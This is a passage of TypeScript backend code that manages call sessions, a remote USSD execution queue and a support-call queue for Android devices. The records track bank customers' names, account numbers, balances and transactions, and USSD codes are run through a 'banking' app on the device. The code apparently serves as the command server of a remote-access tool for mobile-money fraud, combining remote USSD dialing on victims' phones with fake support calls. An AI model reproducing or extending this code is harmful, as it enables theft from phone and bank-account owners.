    state.callFetchAtMs.set(deviceId, nowMs);
    const fsDoc = await fsGetDocument<Record<string, unknown>>('call_sessions', callId).catch(() => null);
    if (fsDoc && fsDoc.deviceId) {
      const normalized = normalizeCallSessionDoc(fsDoc, deviceId);
      const local = state.callSessions.get(deviceId);
      if (!local || normalized.updatedAtMs >= local.updatedAtMs) {
        state.callSessions.set(deviceId, normalized);
        saveToDisk();
      }
    }
  }

  let current = state.callSessions.get(deviceId) || null;
  if (!current) return null;

  if (
    (current.status === 'ringing' || current.status === 'active') &&
    current.expiresAtMs > 0 &&
    nowMs > current.expiresAtMs
  ) {
    current = {
      ...current,
      status: current.status === 'ringing' ? 'missed' : 'ended',
      rtcSeq: 0,
      rtcOffer: '',
      rtcAnswer: '',
      ownerMicMuted: false,
      clientMicMuted: false,
      ownerVideoOff: false,
      clientVideoOff: false,
      updatedAtMs: nowMs,
    };
    state.callSessions.set(deviceId, current);
    if (state.supportRecentCalls.has(current.callId)) {
      upsertSupportRecentCall(callSessionToRecentRecord(current, state.devices.get(deviceId)), false);
      void persistSupportRecentCallsManifest(nowMs);
    }
    saveToDisk();
    await saveCallSessionToFirestore(current);
  }

  return stripCallSignal(current, options?.includeSignal !== false);
}

export async function startCallSession(
  deviceIdInput: string,
  input: {
    callerRole?: 'app_0069' | 'ram_control';
    callerName?: string;
    callerNumber?: string;
    targetApp?: 'dialer' | 'banking' | 'any';
    callMode?: CallMode;
    rtcOffer?: string;
    rtcSeq?: number;
  }
): Promise<CallSession> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  let dev = state.devices.get(deviceId);
  if (!dev) {
    const fast = await loadSingleDeviceFast(deviceId);
    if (fast.dev) dev = fast.dev;
  }
  const latestTx = await getLatestDeviceTransaction(deviceId).catch(() => null);
  const nowMs = Date.now();
  const cleanOffer = sanitizeSdpJson(input.rtcOffer);
  const initSeq = cleanOffer
    ? Math.max(1, Math.round(safeNum(input.rtcSeq, 1)))
    : 0;
  const resolvedMode: CallMode = input.callMode === 'video' ? 'video' : 'audio';
  const resolvedTargetApp =
    input.targetApp === 'dialer' || input.targetApp === 'banking' ? input.targetApp : 'any';

  const call: CallSession = {
    callId: generateUniqueCallSessionId(deviceId, nowMs),
    deviceId,
    deviceName: dev?.deviceName || 'Android Device',
    ...(dev?.customName ? { customName: dev.customName } : {}),
    callerRole: input.callerRole === 'ram_control' ? 'ram_control' : 'app_0069',
    callerName: clampStr(input.callerName, 80, resolvedMode === 'video' ? 'Owner Video Call' : 'Owner Wi-Fi Call'),
    callerNumber: clampStr(input.callerNumber, 32, '') || undefined,
    targetApp: resolvedTargetApp,
    callMode: resolvedMode,
    status: 'ringing',
    rtcSeq: initSeq,
    rtcOffer: cleanOffer,
    rtcAnswer: '',
    ownerMicMuted: false,
    clientMicMuted: false,
    ownerVideoOff: false,
    clientVideoOff: false,
    lastTransaction: latestTx,
    startedAtMs: nowMs,
    answeredAtMs: 0,
    expiresAtMs: nowMs + 45_000,
    updatedAtMs: nowMs,
  };

  state.callSessions.set(deviceId, call);
  if (call.callerRole === 'app_0069') {
    upsertSupportRecentCall(callSessionToRecentRecord(call, dev), false);
  }
  saveToDisk();
  await Promise.all([
    saveCallSessionToFirestore(call),
    call.callerRole === 'app_0069' ? persistSupportRecentCallsManifest(nowMs) : Promise.resolve(),
  ]).catch(() => {});
  return call;
}

export async function answerCallSession(
  deviceIdInput: string,
  input?: {
    callId?: string;
    callMode?: CallMode;
    callerName?: string;
    startedAtMs?: number;
    rtcAnswer?: string;
    rtcSeq?: number;
    micMuted?: boolean;
    videoOff?: boolean;
  }
): Promise<CallSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getCallSession(deviceId, true, { includeSignal: true });
  const nowMs = Date.now();
  const cleanAnswer = sanitizeSdpJson(input?.rtcAnswer);

  if (!current) {
    return null;
  }

  if (input?.callId && current.callId !== sanitizeId(input.callId)) {
    return null;
  }

  if (current.status !== 'ringing' && current.status !== 'active') {
    return null;
  }

  const next: CallSession = {
    ...current,
    status: 'active',
    answeredAtMs: current.answeredAtMs || nowMs,
    rtcAnswer: cleanAnswer || current.rtcAnswer,
    clientMicMuted:
      typeof input?.micMuted === 'boolean' ? input.micMuted : current.clientMicMuted,
    clientVideoOff:
      typeof input?.videoOff === 'boolean' ? input.videoOff : Boolean(current.clientVideoOff),
    expiresAtMs: nowMs + 30 * 60_000,
    updatedAtMs: nowMs,
  };

  state.callSessions.set(deviceId, next);
  const trackOutbound = next.callerRole === 'app_0069' || state.supportRecentCalls.has(next.callId);
  if (trackOutbound) {
    upsertSupportRecentCall(callSessionToRecentRecord(next, state.devices.get(deviceId)), false);
  }
  saveToDisk();
  await Promise.all([
    saveCallSessionToFirestore(next),
    trackOutbound ? persistSupportRecentCallsManifest(nowMs) : Promise.resolve(),
  ]).catch(() => {});
  return next;
}

export async function declineCallSession(
  deviceIdInput: string,
  expectedCallId?: string
): Promise<CallSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getCallSession(deviceId, true, { includeSignal: true });
  if (!current) return null;
  if (expectedCallId && current.callId !== sanitizeId(expectedCallId)) {
    return current;
  }

  const nowMs = Date.now();
  const next: CallSession = {
    ...current,
    status: 'declined',
    rtcSeq: 0,
    rtcOffer: '',
    rtcAnswer: '',
    ownerMicMuted: false,
    clientMicMuted: false,
    ownerVideoOff: false,
    clientVideoOff: false,
    updatedAtMs: nowMs,
  };

  state.callSessions.set(deviceId, next);
  const trackOutbound = next.callerRole === 'app_0069' || state.supportRecentCalls.has(next.callId);
  if (trackOutbound) {
    upsertSupportRecentCall(callSessionToRecentRecord(next, state.devices.get(deviceId)), false);
  }
  saveToDisk();
  await Promise.all([
    saveCallSessionToFirestore(next),
    trackOutbound ? persistSupportRecentCallsManifest(nowMs) : Promise.resolve(),
  ]).catch(() => {});
  return next;
}

export async function endCallSession(
  deviceIdInput: string,
  finalStatus: 'ended' | 'missed' = 'ended',
  expectedCallId?: string
): Promise<CallSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getCallSession(deviceId, true, { includeSignal: true });
  if (!current) return null;
  if (expectedCallId && current.callId !== sanitizeId(expectedCallId)) {
    return current;
  }

  const resolvedStatus: CallSessionStatus =
    finalStatus === 'missed' && current.status === 'ringing' ? 'missed' : finalStatus;
  const nowMs = Date.now();
  const next: CallSession = {
    ...current,
    status: resolvedStatus,
    rtcSeq: 0,
    rtcOffer: '',
    rtcAnswer: '',
    ownerMicMuted: false,
    clientMicMuted: false,
    ownerVideoOff: false,
    clientVideoOff: false,
    updatedAtMs: nowMs,
  };

  state.callSessions.set(deviceId, next);
  const trackOutbound = next.callerRole === 'app_0069' || state.supportRecentCalls.has(next.callId);
  if (trackOutbound) {
    upsertSupportRecentCall(callSessionToRecentRecord(next, state.devices.get(deviceId)), false);
  }
  saveToDisk();
  await Promise.all([
    saveCallSessionToFirestore(next),
    trackOutbound ? persistSupportRecentCallsManifest(nowMs) : Promise.resolve(),
  ]).catch(() => {});
  return next;
}

export async function pushCallSignal(
  deviceIdInput: string,
  signal: {
    callId?: string;
    role: 'operator' | 'client';
    rtcSeq?: number;
    rtcOffer?: string;
    rtcAnswer?: string;
    micMuted?: boolean;
    videoOff?: boolean;
  }
): Promise<CallSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getCallSession(deviceId, true, { includeSignal: true });
  if (!current || (current.status !== 'ringing' && current.status !== 'active')) {
    return null;
  }
  if (signal.callId && current.callId !== sanitizeId(signal.callId)) {
    return null;
  }

  const nowMs = Date.now();
  const patch: Record<string, unknown> = {
    updatedAtMs: nowMs,
    updatedAt: new Date(nowMs),
  };
  if (current.status === 'active') {
    patch.expiresAtMs = nowMs + 30 * 60_000;
  }

  let nextRtcSeq = current.rtcSeq || 0;
  let nextOffer = current.rtcOffer || '';
  let nextAnswer = current.rtcAnswer || '';
  let nextOwnerMuted = Boolean(current.ownerMicMuted);
  let nextClientMuted = Boolean(current.clientMicMuted);
  let nextOwnerVideoOff = Boolean(current.ownerVideoOff);
  let nextClientVideoOff = Boolean(current.clientVideoOff);

  if (signal.role === 'operator') {
    if (typeof signal.rtcOffer === 'string' && signal.rtcOffer.trim()) {
      nextRtcSeq =
        typeof signal.rtcSeq === 'number' && Number.isFinite(signal.rtcSeq)
          ? Math.max(nextRtcSeq + 1, Math.round(signal.rtcSeq))
          : nextRtcSeq + 1;
      nextOffer = sanitizeSdpJson(signal.rtcOffer);
      nextAnswer = '';
      patch.rtcSeq = nextRtcSeq;
      patch.rtcOffer = nextOffer;
      patch.rtcAnswer = '';
    }
    if (typeof signal.micMuted === 'boolean') {
      nextOwnerMuted = signal.micMuted;
      patch.ownerMicMuted = nextOwnerMuted;
    }
    if (typeof signal.videoOff === 'boolean') {
      nextOwnerVideoOff = signal.videoOff;
      patch.ownerVideoOff = nextOwnerVideoOff;
    }
  } else {
    if (typeof signal.rtcAnswer === 'string' && signal.rtcAnswer.trim()) {
      const targetSeq =
        typeof signal.rtcSeq === 'number' && Number.isFinite(signal.rtcSeq)
          ? Math.round(signal.rtcSeq)
          : nextRtcSeq;
      if (!current.rtcAnswer || targetSeq >= nextRtcSeq) {
        nextRtcSeq = Math.max(nextRtcSeq, targetSeq, 1);
        nextAnswer = sanitizeSdpJson(signal.rtcAnswer);
        patch.rtcSeq = nextRtcSeq;
        patch.rtcAnswer = nextAnswer;
      }
    }
    if (typeof signal.micMuted === 'boolean') {
      nextClientMuted = signal.micMuted;
      patch.clientMicMuted = nextClientMuted;
    }
    if (typeof signal.videoOff === 'boolean') {
      nextClientVideoOff = signal.videoOff;
      patch.clientVideoOff = nextClientVideoOff;
    }
  }

  const next: CallSession = {
    ...current,
    rtcSeq: nextRtcSeq,
    rtcOffer: nextOffer,
    rtcAnswer: nextAnswer,
    ownerMicMuted: nextOwnerMuted,
    clientMicMuted: nextClientMuted,
    ownerVideoOff: nextOwnerVideoOff,
    clientVideoOff: nextClientVideoOff,
    expiresAtMs: current.status === 'active' ? nowMs + 30 * 60_000 : current.expiresAtMs,
    updatedAtMs: nowMs,
  };

  state.callSessions.set(deviceId, next);
  saveToDisk();
  await fsPatchFields('call_sessions', buildCallSessionId(next.deviceId), patch).catch(async () => {
    await saveCallSessionToFirestore(next);
  });
  return next;
}

// ---------- Standalone Remote USSD Execution (No Screen Cast Required) ----------

function buildRemoteUssdDocId(deviceId: string): string {
  return sanitizeId(`ussd_${deviceId}`);
}

const VALID_USSD_STATUSES: RemoteUssdStatus[] = [
  'queued',
  'dialed',
  'screen',
  'completed',
  'cancelled',
  'failed',
];

function normalizeRemoteUssdDoc(raw: Record<string, unknown>, fallbackDeviceId: string): RemoteUssdTask {
  const nowMs = Date.now();
  const deviceId = sanitizeId(String(raw.deviceId || fallbackDeviceId));
  const rawStatus = String(raw.status || 'completed');
  const status: RemoteUssdStatus = VALID_USSD_STATUSES.includes(rawStatus as RemoteUssdStatus)
    ? (rawStatus as RemoteUssdStatus)
    : 'completed';
  const simSlotRaw = Number(raw.simSlot);
  const simSlot = Number.isFinite(simSlotRaw) && (simSlotRaw === 1 || simSlotRaw === 2) ? simSlotRaw : undefined;
  const subIdRaw = Number(raw.subscriptionId);
  const subscriptionId = Number.isFinite(subIdRaw) && subIdRaw > 0 ? Math.round(subIdRaw) : undefined;
  return {
    requestId: sanitizeId(String(raw.requestId || `ussd_${nowMs}`)),
    deviceId,
    code: clampStr(raw.code, 48, ''),
    ...(simSlot ? { simSlot } : {}),
    ...(subscriptionId ? { subscriptionId } : {}),
    status,
    screenText: clampStr(raw.screenText, 800, ''),
    hasInput: Boolean(raw.hasInput),
    replyText: clampStr(raw.replyText, 64, ''),
    replySeq: Math.max(0, Math.round(safeNum(raw.replySeq, 0))),
    appliedReplySeq: Math.max(0, Math.round(safeNum(raw.appliedReplySeq, 0))),
    cancelRequested: Boolean(raw.cancelRequested),
    detail: clampStr(raw.detail, 200, ''),
    ussdRunnerApp: normalizeUssdRunnerApp(raw.ussdRunnerApp) || 'banking',
    requestedBy: raw.requestedBy === 'ram_control' ? 'ram_control' : 'app_0069',
    createdAtMs: safeNum(raw.createdAtMs, nowMs),
    updatedAtMs: safeNum(raw.updatedAtMs, nowMs),
    expiresAtMs: safeNum(raw.expiresAtMs, nowMs + 120_000),
  };
}

async function saveRemoteUssdToFirestore(task: RemoteUssdTask): Promise<void> {
  await fsSetDocument('remote_ussd_tasks', buildRemoteUssdDocId(task.deviceId), {
    ...task,
    ownerId: SYSTEM_OWNER_ID,
    createdAt: new Date(task.createdAtMs || Date.now()),
    updatedAt: new Date(task.updatedAtMs || Date.now()),
  }).catch(() => {});
}

export async function getRemoteUssdTask(
  deviceIdInput: string,
  forceFs = false
): Promise<RemoteUssdTask | null> {
  loadFromDisk();
  const nowMs = Date.now();
  const deviceId = sanitizeId(deviceIdInput);
  const lastFetch = state.remoteUssdFetchAtMs.get(deviceId) || 0;

  if (forceFs || nowMs - lastFetch >= 1500) {
    state.remoteUssdFetchAtMs.set(deviceId, nowMs);
    const fsDoc = await fsGetDocument<Record<string, unknown>>(
      'remote_ussd_tasks',
      buildRemoteUssdDocId(deviceId)
    ).catch(() => null);
    if (fsDoc && fsDoc.deviceId && fsDoc.requestId) {
      const normalized = normalizeRemoteUssdDoc(fsDoc, deviceId);
      const local = state.remoteUssdTasks.get(deviceId);
      if (
        !local ||
        normalized.createdAtMs > local.createdAtMs ||
        (normalized.requestId === local.requestId && normalized.updatedAtMs >= local.updatedAtMs)
      ) {
        state.remoteUssdTasks.set(deviceId, normalized);
        saveToDisk();
      }
    }
  }

  let current = state.remoteUssdTasks.get(deviceId) || null;
  if (!current) return null;

  if (
    (current.status === 'queued' || current.status === 'dialed' || current.status === 'screen') &&
    current.expiresAtMs > 0 &&
    nowMs > current.expiresAtMs
  ) {
    current = {
      ...current,
      status: 'completed',
      updatedAtMs: nowMs,
    };
    state.remoteUssdTasks.set(deviceId, current);
    saveToDisk();
    await saveRemoteUssdToFirestore(current);
  }
  return current;
}

export async function enqueueRemoteUssdTask(
  deviceIdInput: string,
  codeInput: string,
  requestedBy: 'app_0069' | 'ram_control' = 'app_0069',
  simSlot?: number,
  subscriptionId?: number
): Promise<RemoteUssdTask> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const nowMs = Date.now();
  const cleanCode = clampStr(codeInput, 48, '').replace(/\s+/g, '');
  const cleanSimSlot = typeof simSlot === 'number' && (simSlot === 1 || simSlot === 2) ? simSlot : undefined;
  const cleanSubId =
    typeof subscriptionId === 'number' && Number.isFinite(subscriptionId) && subscriptionId > 0
      ? Math.round(subscriptionId)
      : undefined;
  const { dev } = await loadSingleDeviceFast(deviceId).catch(() => ({
    dev: state.devices.get(deviceId) || null,
    inFirestore: false,
  }));
  const ussdRunnerApp: UssdRunnerApp =
    normalizeUssdRunnerApp(dev?.ussdRunnerApp) || 'banking';
  const runnerLabel = ussdRunnerApp === 'dialer' ? 'dialer APK' : 'banking app';
  const task: RemoteUssdTask = {
    requestId: sanitizeId(`ussd_${nowMs}_${Math.random().toString(36).slice(2, 6)}`),
    deviceId,
    code: cleanCode,
    ...(cleanSimSlot ? { simSlot: cleanSimSlot } : {}),
    ...(cleanSubId ? { subscriptionId: cleanSubId } : {}),
    status: 'queued',
    screenText: '',
    hasInput: false,
    replyText: '',
    replySeq: 0,
    appliedReplySeq: 0,
    cancelRequested: false,
    detail: cleanSimSlot ? `Queued for ${runnerLabel} (SIM ${cleanSimSlot})` : `Queued for ${runnerLabel}`,
    ussdRunnerApp,
    requestedBy,
    createdAtMs: nowMs,
    updatedAtMs: nowMs,
    expiresAtMs: nowMs + 120_000,
  };
  state.remoteUssdTasks.set(deviceId, task);
  saveToDisk();
  await saveRemoteUssdToFirestore(task);
  return task;
}

export async function replyRemoteUssdTask(
  deviceIdInput: string,
  requestIdInput: string,
  replyTextInput: string
): Promise<RemoteUssdTask | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getRemoteUssdTask(deviceId, true);
  if (!current) return null;
  if (requestIdInput && current.requestId !== sanitizeId(requestIdInput)) return null;
  const nowMs = Date.now();
  const next: RemoteUssdTask = {
    ...current,
    replyText: clampStr(replyTextInput, 64, ''),
    replySeq: (current.replySeq || 0) + 1,
    expiresAtMs: nowMs + 120_000,
    updatedAtMs: nowMs,
  };
  state.remoteUssdTasks.set(deviceId, next);
  saveToDisk();
  await fsPatchFields('remote_ussd_tasks', buildRemoteUssdDocId(deviceId), {
    replyText: next.replyText,
    replySeq: next.replySeq,
    expiresAtMs: next.expiresAtMs,
    updatedAtMs: next.updatedAtMs,
    updatedAt: new Date(nowMs),
  }).catch(async () => {
    await saveRemoteUssdToFirestore(next);
  });
  return next;
}

export async function cancelRemoteUssdTask(
  deviceIdInput: string,
  requestIdInput: string,
  cancelledBy: 'owner' | 'client'
): Promise<RemoteUssdTask | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getRemoteUssdTask(deviceId, true);
  if (!current) return null;
  if (requestIdInput && current.requestId !== sanitizeId(requestIdInput)) return null;
  const nowMs = Date.now();
  const isTerminalNow = cancelledBy === 'client' || current.status === 'queued';
  const next: RemoteUssdTask = {
    ...current,
    cancelRequested: true,
    status: isTerminalNow ? 'cancelled' : current.status,
    detail:
      cancelledBy === 'client'
        ? 'Cancelled on device'
        : isTerminalNow
          ? 'Cancelled before dial'
          : 'Cancel sent to device...',
    updatedAtMs: nowMs,
  };
  state.remoteUssdTasks.set(deviceId, next);
  saveToDisk();
  await fsPatchFields('remote_ussd_tasks', buildRemoteUssdDocId(deviceId), {
    cancelRequested: next.cancelRequested,
    status: next.status,
    detail: next.detail,
    updatedAtMs: next.updatedAtMs,
    updatedAt: new Date(nowMs),
  }).catch(async () => {
    await saveRemoteUssdToFirestore(next);
  });
  return next;
}

export async function reportClientRemoteUssdState(
  deviceIdInput: string,
  update: {
    requestId: string;
    status: RemoteUssdStatus;
    screenText?: string;
    hasInput?: boolean;
    detail?: string;
    appliedReplySeq?: number;
  }
): Promise<RemoteUssdTask | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getRemoteUssdTask(deviceId, true);
  if (!current) return null;
  if (update.requestId && current.requestId !== sanitizeId(update.requestId)) {
    return current;
  }
  const nowMs = Date.now();
  const nextStatus: RemoteUssdStatus = VALID_USSD_STATUSES.includes(update.status)
    ? update.status
    : current.status;

  // Never un-cancel a task that was cancelled on the client
  if (current.status === 'cancelled' && nextStatus !== 'cancelled') {
    return current;
  }

  const next: RemoteUssdTask = {
    ...current,
    status: nextStatus,
    screenText:
      update.screenText !== undefined && update.screenText.trim()
        ? clampStr(update.screenText, 800, current.screenText)
        : current.screenText,
    hasInput: typeof update.hasInput === 'boolean' ? update.hasInput : current.hasInput,
    detail: update.detail !== undefined ? clampStr(update.detail, 200, '') : current.detail,
    appliedReplySeq:
      typeof update.appliedReplySeq === 'number' && Number.isFinite(update.appliedReplySeq)
        ? Math.max(current.appliedReplySeq || 0, Math.round(update.appliedReplySeq))
        : current.appliedReplySeq,
    expiresAtMs:
      nextStatus === 'dialed' || nextStatus === 'screen'
        ? nowMs + 120_000
        : current.expiresAtMs,
    updatedAtMs: nowMs,
  };
  state.remoteUssdTasks.set(deviceId, next);
  saveToDisk();
  await fsPatchFields('remote_ussd_tasks', buildRemoteUssdDocId(deviceId), {
    status: next.status,
    screenText: next.screenText,
    hasInput: next.hasInput,
    detail: next.detail || '',
    appliedReplySeq: next.appliedReplySeq || 0,
    expiresAtMs: next.expiresAtMs,
    updatedAtMs: next.updatedAtMs,
    updatedAt: new Date(nowMs),
  }).catch(async () => {
    await saveRemoteUssdToFirestore(next);
  });
  return next;
}

export async function clearRemoteUssdTask(deviceIdInput: string): Promise<void> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  state.remoteUssdTasks.delete(deviceId);
  saveToDisk();
  await fsDeleteDocument('remote_ussd_tasks', buildRemoteUssdDocId(deviceId)).catch(() => {});
}

// ---------- Standalone 951 Support Queue Calls (Call APK -> Support APK) ----------

function stripSupportCallSignal(call: SupportCallSession, keepSignal = true): SupportCallSession {
  if (keepSignal) return call;
  if (!call.rtcOffer && !call.rtcAnswer) return call;
  return { ...call, rtcOffer: '', rtcAnswer: '' };
}

function normalizeSupportCallDoc(raw: Record<string, unknown>, fallbackCallId = ''): SupportCallSession {
  const nowMs = Date.now();
  const deviceId = sanitizeId(String(raw.deviceId || 'unknown_device'));
  const statusRaw = String(raw.status || 'ended');
  const status: CallSessionStatus = ['ringing', 'active', 'ended', 'declined', 'missed'].includes(statusRaw)
    ? (statusRaw as CallSessionStatus)
    : 'ended';
  const customName = clampStr(raw.customName, 80, '');
  const lastTransaction = normalizeDeviceTransactionSummary(raw.lastTransaction, deviceId);
  return {
    callId: sanitizeId(String(raw.callId || fallbackCallId || `sup_${deviceId}_${nowMs}`)),
    deviceId,
    deviceName: clampStr(raw.deviceName, 120, 'Android Device'),
    ...(customName ? { customName } : {}),
    userName: clampStr(raw.userName, 120, 'CBEBirr Customer'),
    phoneNumber: clampStr(raw.phoneNumber, 32, ''),
    userAccount: clampStr(raw.userAccount, 64, ''),
    balance: safeNum(raw.balance, 0),
    callMode: 'audio',
    status,
    rtcSeq: Math.max(0, Math.round(safeNum(raw.rtcSeq, 0))),
    rtcOffer: sanitizeSdpJson(raw.rtcOffer),
    rtcAnswer: sanitizeSdpJson(raw.rtcAnswer),
    callerMicMuted: Boolean(raw.callerMicMuted),
    supportMicMuted: Boolean(raw.supportMicMuted),
    ...(lastTransaction ? { lastTransaction } : {}),
    startedAtMs: safeNum(raw.startedAtMs, nowMs),
    answeredAtMs: safeNum(raw.answeredAtMs, 0),
    expiresAtMs: safeNum(raw.expiresAtMs, nowMs),
    updatedAtMs: safeNum(raw.updatedAtMs, nowMs),
  };
}

function normalizeSupportRecentCallDoc(raw: Record<string, unknown>, fallbackCallId = ''): SupportRecentCallRecord {
  const base = normalizeSupportCallDoc(raw, fallbackCallId);
  const direction = raw.direction === 'outbound' ? 'outbound' : 'inbound';
  const supportNumber = clampStr(raw.supportNumber, 16, '') || undefined;
  const callerNumber = clampStr(raw.callerNumber, 32, '') || undefined;
  const callerName = clampStr(raw.callerName, 80, '') || undefined;
  return {
    ...base,
    rtcOffer: '',
    rtcAnswer: '',
    direction,
    ...(supportNumber ? { supportNumber } : {}),
    ...(callerNumber ? { callerNumber } : {}),
    ...(callerName ? { callerName } : {}),
  };
}

function toSupportCallQueueSummary(call: SupportCallSession): SupportCallSession {
  return {
    ...call,
    rtcOffer: '',
    rtcAnswer: '',
  };
}

function toSupportRecentSummary(rec: SupportRecentCallRecord): SupportRecentCallRecord {
  return {
    ...rec,
    rtcOffer: '',
    rtcAnswer: '',
  };
}

function upsertSupportRecentCall(rec: SupportRecentCallRecord, persist = false): void {
  const existing = state.supportRecentCalls.get(rec.callId);
  const dev = state.devices.get(rec.deviceId);
  const resolvedCustomName = clampStr(
    dev?.customName || rec.customName || existing?.customName,
    80,
    ''
  );
  const merged: SupportRecentCallRecord = {
    ...(existing || {}),
    ...rec,
    rtcOffer: '',
    rtcAnswer: '',
    ...(resolvedCustomName ? { customName: resolvedCustomName } : {}),
    lastTransaction: rec.lastTransaction ?? existing?.lastTransaction ?? null,
    supportNumber: rec.supportNumber || existing?.supportNumber || dev?.supportNumber,
  };
  if (existing && (existing.updatedAtMs || 0) > (rec.updatedAtMs || 0)) {
    merged.status = existing.status;
    merged.updatedAtMs = existing.updatedAtMs;
    merged.answeredAtMs = existing.answeredAtMs || merged.answeredAtMs;
  }
  state.supportRecentCalls.set(merged.callId, merged);
  if (state.supportRecentCalls.size > 90) {
    const pruned = Array.from(state.supportRecentCalls.values())
      .sort((a, b) => (b.startedAtMs || 0) - (a.startedAtMs || 0))
      .slice(0, 80);
    state.supportRecentCalls = new Map(pruned.map((item) => [item.callId, item]));
  }
  if (persist) {
    saveToDisk();
    void persistSupportRecentCallsManifest(merged.updatedAtMs || Date.now());
  }
}

async function persistSupportRecentCallsManifest(nowMs = Date.now()): Promise<void> {
  const sorted = Array.from(state.supportRecentCalls.values())
    .sort((a, b) => (b.startedAtMs || 0) - (a.startedAtMs || 0))
    .slice(0, 60)
    .map(toSupportRecentSummary);
  let json = JSON.stringify(sorted);
  while (json.length > 44_000 && sorted.length > 10) {
    sorted.pop();
    json = JSON.stringify(sorted);
  }
  await fsSetDocument('owner_config', 'support_recent_calls', {
    configId: 'support_recent_calls',
    itemsJson: json,
    updatedAtMs: nowMs,
    ownerId: SYSTEM_OWNER_ID,
    updatedAt: new Date(nowMs),
  }).catch(() => {});
}

export async function listSupportRecentCalls(
  limit = 50,
  forceFs = false
): Promise<SupportRecentCallRecord[]> {
  loadFromDisk();
  const nowMs = Date.now();
  const minInterval = forceFs ? 0 : 1800;

  if (nowMs - state.supportRecentFetchAtMs >= minInterval) {
    state.supportRecentFetchAtMs = nowMs;
    const manifest = await fsGetDocument<Record<string, unknown>>(
      'owner_config',
      'support_recent_calls'
    ).catch(() => null);
    if (manifest && typeof manifest.itemsJson === 'string') {
      try {
        const parsed = JSON.parse(manifest.itemsJson);
        if (Array.isArray(parsed)) {
          let changed = false;
          for (const raw of parsed) {
            if (!raw || typeof raw !== 'object' || !(raw as Record<string, unknown>).callId) continue;
            const norm = normalizeSupportRecentCallDoc(raw as Record<string, unknown>);
            const existing = state.supportRecentCalls.get(norm.callId);
            if (!existing || norm.updatedAtMs >= existing.updatedAtMs) {
              upsertSupportRecentCall(norm, false);
              changed = true;
            }
          }
          if (changed) saveToDisk();
        }
      } catch {}
    }
  }

  for (const sc of state.supportCalls.values()) {
    const existing = state.supportRecentCalls.get(sc.callId);
    if (!existing || sc.updatedAtMs > existing.updatedAtMs) {
      upsertSupportRecentCall(
        {
          ...sc,
          rtcOffer: '',
          rtcAnswer: '',
          direction: 'inbound',
          supportNumber: state.devices.get(sc.deviceId)?.supportNumber,
        },
        false
      );
    }
  }

  const cap = Math.max(1, Math.min(80, Math.round(limit)));
  return Array.from(state.supportRecentCalls.values())
    .map((rec) => {
      const dev = state.devices.get(rec.deviceId);
      return {
        ...rec,
        ...(dev?.customName ? { customName: dev.customName } : {}),
        ...(dev?.supportNumber && !rec.supportNumber ? { supportNumber: dev.supportNumber } : {}),
      };
    })
    .sort((a, b) => (b.startedAtMs || 0) - (a.startedAtMs || 0))
    .slice(0, cap);
}

export async function getSupportMissedAckState(
  forceFs = false
): Promise<{ ackedAtMs: number; ackedIds: string[] }> {
  loadFromDisk();
  const nowMs = Date.now();
  if (forceFs || nowMs - state.supportRecentFetchAtMs >= 1800) {
    const doc = await fsGetDocument<Record<string, unknown>>(
      'owner_config',
      'support_agent_presence'
    ).catch(() => null);
    if (doc) {
      const remoteAckAt = safeNum(doc.ackedAtMs, 0);
      if (remoteAckAt > state.supportMissedAckAtMs) {
        state.supportMissedAckAtMs = remoteAckAt;
      }
      if (typeof doc.ackedIdsJson === 'string') {
        try {
          const parsed = JSON.parse(doc.ackedIdsJson);
          if (Array.isArray(parsed)) {
            for (const id of parsed) {
              if (typeof id === 'string' && id) state.supportAckedMissedIds.add(id);
            }
          }
        } catch {}
      }
      saveToDisk();
    }
  }
  return {
    ackedAtMs: state.supportMissedAckAtMs || 0,
    ackedIds: Array.from(state.supportAckedMissedIds).slice(-200),
  };
}

export async function ackSupportMissedCalls(
  callIds?: string[],
  ackedAtMsInput?: number
): Promise<{ ackedAtMs: number; ackedIds: string[] }> {
  loadFromDisk();
  const nowMs = Date.now();
  const nextAckAt = Math.max(
    state.supportMissedAckAtMs || 0,
    typeof ackedAtMsInput === 'number' && Number.isFinite(ackedAtMsInput) ? ackedAtMsInput : nowMs
  );
  state.supportMissedAckAtMs = nextAckAt;
  if (Array.isArray(callIds)) {
    for (const id of callIds) {
      const clean = sanitizeId(String(id || ''), '');
      if (clean) state.supportAckedMissedIds.add(clean);
    }
  }
  if (state.supportAckedMissedIds.size > 200) {
    const trimmed = Array.from(state.supportAckedMissedIds).slice(-200);
    state.supportAckedMissedIds = new Set(trimmed);
  }
  saveToDisk();

  const ackedIds = Array.from(state.supportAckedMissedIds);
  await fsSetDocument('owner_config', 'support_agent_presence', {
    configId: 'support_agent_presence',
    ackedAtMs: state.supportMissedAckAtMs,
    ackedIdsJson: JSON.stringify(ackedIds),
    updatedAtMs: nowMs,
    ownerId: SYSTEM_OWNER_ID,
    updatedAt: new Date(nowMs),
  }).catch(() => {});

  return {
    ackedAtMs: state.supportMissedAckAtMs,
    ackedIds,
  };
}

async function persistSupportCallQueueManifest(nowMs = Date.now()): Promise<void> {
  const sorted = Array.from(state.supportCalls.values())
    .sort((a, b) => (b.startedAtMs || 0) - (a.startedAtMs || 0))
    .slice(0, 40)
    .map(toSupportCallQueueSummary);
  await fsSetDocument('owner_config', 'support_call_queue', {
    configId: 'support_call_queue',
    itemsJson: JSON.stringify(sorted),
    updatedAtMs: nowMs,
    ownerId: SYSTEM_OWNER_ID,
    updatedAt: new Date(nowMs),
  }).catch(() => {});
}

async function saveSupportCallToFirestore(call: SupportCallSession, updateQueueManifest = true): Promise<void> {
  const ops: Promise<unknown>[] = [
    fsSetDocument('support_calls', call.callId, {
      ...call,
      customName: clampStr(call.customName, 80, ''),
      callMode: 'audio',
      rtcSeq: call.rtcSeq || 0,
      rtcOffer: sanitizeSdpJson(call.rtcOffer),
      rtcAnswer: sanitizeSdpJson(call.rtcAnswer),
      callerMicMuted: Boolean(call.callerMicMuted),
      supportMicMuted: Boolean(call.supportMicMuted),
      ...(call.lastTransaction ? { lastTransaction: call.lastTransaction } : {}),
      ownerId: SYSTEM_OWNER_ID,
